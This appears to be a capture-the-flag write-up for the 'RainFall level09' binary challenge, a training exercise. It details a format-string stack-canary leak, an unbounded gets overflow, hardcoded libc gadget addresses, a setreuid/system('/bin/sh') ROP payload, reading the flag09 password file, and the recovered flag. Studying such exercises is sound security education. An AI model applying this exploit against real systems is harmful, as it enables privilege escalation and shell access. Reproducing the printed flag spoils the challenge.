# RainFall level09 — `neuromancer` (canary leak + unbounded gets BOF)

- **Goal**: As `level09`, obtain `/home/flag09/.pass` (uid 1026).
- **Flag**: `kl9th7ox72218n3jlf554eymtlaynogo`
- **Two vulnerabilities**: format string in `console_handshake` (canary leak) + unbounded `gets` overflow in `process_input`.
- **Technique**: leak canary → `gets` overflow → `setreuid(1026,1026)` + `system("/bin/sh")` (no stack pivot).

---

## 1. Protections

| Protection | State | Response |
| --- | --- | --- |
| Stack Canary | Enabled | leak, then re-insert |
| NX | Enabled | ROP |
| PIE | Disabled | libc fixed base |
| CET | Not enforced | ret-based ROP works |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

Flow: `main → handle_command → info_leak → console_handshake(format) → process_input(gets)`.

> **Bonus**: `info_leak` prints the runtime `puts@libc` address for free (with ASLR on, that one line computes the base). Unused here since ASLR is off.

---

## 2. The Two Vulnerabilities

```c
// console_handshake — format string (canary = %15$p)
char buf[80]; fgets(buf, 0x40, stdin); printf(buf);

// process_input — unbounded gets overflow
char buf[136]; gets(buf);   // 136 bytes before canary (0x90 - 0x8)
```

Layout:
```
offset   0 : 136 bytes padding
offset 136 : leaked canary (8)
offset 144 : 8 bytes filler (saved rbp)
offset 152 : ROP chain (return address)
```

**Unbounded overflow → the ROP chain lands directly on the real stack → no pivot needed** (the decisive difference from level08).

### Stack diagram — frame of `process_input` at `gets()`

```
 high addr ┌────────────────────────┐
  off 152  │ ROP chain               │ ◄── setreuid(1026,1026); system("/bin/sh")
           ├────────────────────────┤ ◄── return address
  off 144  │ saved RBP      (8)       │ ◄── b"B"*8
  off 136  │ stack canary   (8)       │ ◄── p64(canary)   ← leaked via printf %15$p
           ├────────────────────────┤
  off 0    │ buf padding   (136)      │ ◄── b"A"*136   gets() ▲  (unbounded)
 low addr  └────────────────────────┘

payload = b"A"*136 + p64(canary) + b"B"*8 + rop
```

Because `gets` is unbounded, the chain sits **directly on the real stack** (which
has room for `system`), so no stack pivot and no `one_gadget` — unlike level08.

---

## 3. ROP Chain — `setreuid` + `system`

```
[ret] (alignment, if needed)
setreuid(1026, 1026) ; pop rdi; &"/bin/sh" ; system
```
Addresses **hardcoded** (ASLR off): `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`.

**Design decisions (level07·08 lessons):**
- **No pivot** → ROP directly on the real stack.
- **Choose `system` (not execve)**: the real stack has plenty of room → `do_system` works fine, and `pop rdx` (absent in glibc 2.39) isn't needed. (Rule: real stack → `system`; .bss pivot → `execve`/one_gadget.)
- **`gets` `0x0a` trap**: the addresses are `0x0a`-free; if the random canary contains `0x0a`, that single-shot run fails → `run_all.sh` retries. (0x00 is harmless.)
- **`movaps` alignment**: **0 alignment rets** here (hardcoded; the `RET_GADGET` line is commented out — add it only if `system` segfaults).

---

## 4. Full attack chain

```
%15$p                      leak: stack canary
136(pad) + canary + 8(saved rbp) + ROP   unbounded gets overflow (no pivot)
ROP from the return address (real stack):
  setreuid(1026,1026) ; pop rdi; &"/bin/sh" ; system
cat /home/flag09/.pass
```

**Result:**
```
canary = 0xc1e11632e443f400
uid=1026(flag09) gid=1012(level09) ...
kl9th7ox72218n3jlf554eymtlaynogo
===DONE===
```

> Implementation is the same **pwntools + SSH, single-shot** pattern as level06: (1) `recvuntil`/leak the canary (`%15$p`) → (2) `sendline` the canary-restored payload → (3) `cat` the flag. Alignment is hardcoded (0 rets).

---

## 5. Likely Q&A

- **Why no pivot?** → `gets` is unbounded → put the ROP chain directly on the real stack.
- **Why system (not execve)?** → Real stack has room → `do_system` works, no `pop rdx` needed. (level08's .bss pivot used execve.)
- **gets 0x0a?** → Exclude 0x0a in gadgets/addresses; if the canary contains it, retry.
- **info_leak?** → Free `puts` runtime address — a backdoor for ASLR-on targets (unused here since ASLR is off).

## References
- nm: https://man7.org/linux/man-pages/man1/nm.1.html
- `gets` hazard: https://man7.org/linux/man-pages/man3/gets.3.html
- ret2libc / alignment: https://ir0nstone.gitbook.io/notes/binexp

> **Fact-check**: canary (`%15$p`), padding (136), libc offsets, flag09 uid (1026) — measured on this machine (ASLR off, glibc 2.39).
